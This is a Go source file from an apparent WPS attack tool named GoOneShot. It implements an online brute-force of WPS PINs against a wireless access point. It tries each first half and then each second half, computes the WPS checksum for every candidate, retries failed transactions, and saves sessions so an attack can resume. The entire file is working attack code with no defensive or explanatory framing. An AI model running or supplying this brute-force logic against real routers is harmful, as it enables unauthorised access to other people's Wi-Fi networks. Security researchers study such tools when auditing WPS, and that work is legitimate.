package attack

import (
	"fmt"
	"strconv"
	"strings"
	"time"

	"GoOneShot/internal/report"
	"GoOneShot/internal/ui"
	"GoOneShot/internal/wps"
)

// BruteforceStatus tracks online bruteforce attempts.
type BruteforceStatus struct {
	StartTime       string
	Mask            string
	lastAttemptTime float64
	attemptsTimes   []float64
	counter         int
	statisticsPer   int
}

// NewBruteforceStatus creates an attempt counter.
func NewBruteforceStatus() *BruteforceStatus {
	return &BruteforceStatus{
		StartTime:       time.Now().Format("2006-01-02 15:04:05"),
		lastAttemptTime: float64(time.Now().UnixNano()) / 1e9,
		statisticsPer:   5,
	}
}

func (b *BruteforceStatus) displayStatus() {
	if len(b.attemptsTimes) == 0 {
		return
	}
	var sum float64
	for _, t := range b.attemptsTimes {
		sum += t
	}
	avg := sum / float64(len(b.attemptsTimes))

	var percentage float64
	if len(b.Mask) == 4 {
		v, _ := strconv.Atoi(b.Mask)
		percentage = float64(v) / 11000 * 100
	} else {
		v, _ := strconv.Atoi(b.Mask[4:])
		percentage = ((10000.0 / 11000) + (float64(v) / 11000)) * 100
	}
	fmt.Printf("[*] %.2f%% complete @ %s (%.2f seconds/pin)\n", percentage, b.StartTime, avg)
}

func (b *BruteforceStatus) registerAttempt(mask string) {
	b.Mask = mask
	b.counter++
	now := float64(time.Now().UnixNano()) / 1e9
	b.attemptsTimes = append(b.attemptsTimes, now-b.lastAttemptTime)
	if len(b.attemptsTimes) > 15 {
		b.attemptsTimes = b.attemptsTimes[len(b.attemptsTimes)-15:]
	}
	b.lastAttemptTime = now
	if b.counter == b.statisticsPer {
		b.counter = 0
		b.displayStatus()
	}
}

// SmartBruteforce runs online PIN bruteforce (with session restore).
func (c *Companion) SmartBruteforce(bssid, startPin string, delay float64) {
	var mask string
	if len(startPin) < 4 {
		if sess, ok := report.LoadSession(c.sessionsDir, bssid); ok {
			if strings.ToLower(ui.Readln(fmt.Sprintf("[?] Restore previous session for %s? [n/Y] ", bssid))) != "n" {
				mask = sess
			} else {
				mask = "0000"
			}
		} else {
			mask = "0000"
		}
	} else if len(startPin) > 7 {
		mask = startPin[:7]
	} else {
		mask = startPin
	}

	c.bruteforce = NewBruteforceStatus()
	c.bruteforce.Mask = mask

	if len(mask) == 4 {
		fHalf, ok := c.firstHalfBruteforce(bssid, mask, delay)
		if ok && c.status.Status != "GOT_PSK" {
			c.secondHalfBruteforce(bssid, fHalf, "001", delay)
		}
	} else if len(mask) == 7 {
		c.secondHalfBruteforce(bssid, mask[:4], mask[4:], delay)
	}

	report.SaveSession(c.sessionsDir, bssid, c.bruteforce.Mask)
}

func (c *Companion) firstHalfBruteforce(bssid, fHalf string, delay float64) (string, bool) {
	for {
		fv, _ := strconv.Atoi(fHalf)
		if fv >= 10000 {
			break
		}
		t, _ := strconv.ParseInt(fHalf+"000", 10, 64)
		pin := fmt.Sprintf("%s000%d", fHalf, wps.Checksum(t))
		c.SingleConnection(bssid, pin, false, false, false, false, false)
		if c.status.IsFirstHalfValid() {
			fmt.Println("[+] First half found")
			return fHalf, true
		} else if c.status.Status == "WPS_FAIL" {
			fmt.Println("[!] WPS transaction failed, re-trying last pin")
			return c.firstHalfBruteforce(bssid, fHalf, delay)
		}
		fHalf = fmt.Sprintf("%04d", fv+1)
		c.bruteforce.registerAttempt(fHalf)
		if delay > 0 {
			time.Sleep(time.Duration(delay * float64(time.Second)))
		}
		if Interrupted() {
			return "", false
		}
	}
	fmt.Println("[-] First half not found")
	return "", false
}

func (c *Companion) secondHalfBruteforce(bssid, fHalf, sHalf string, delay float64) (string, bool) {
	for {
		sv, _ := strconv.Atoi(sHalf)
		if sv >= 1000 {
			break
		}
		t, _ := strconv.ParseInt(fHalf+sHalf, 10, 64)
		pin := fmt.Sprintf("%s%s%d", fHalf, sHalf, wps.Checksum(t))
		c.SingleConnection(bssid, pin, false, false, false, false, false)
		if c.status.LastMMsg > 6 {
			return pin, true
		} else if c.status.Status == "WPS_FAIL" {
			fmt.Println("[!] WPS transaction failed, re-trying last pin")
			return c.secondHalfBruteforce(bssid, fHalf, sHalf, delay)
		}
		sHalf = fmt.Sprintf("%03d", sv+1)
		c.bruteforce.registerAttempt(fHalf + sHalf)
		if delay > 0 {
			time.Sleep(time.Duration(delay * float64(time.Second)))
		}
		if Interrupted() {
			return "", false
		}
	}
	return "", false
}
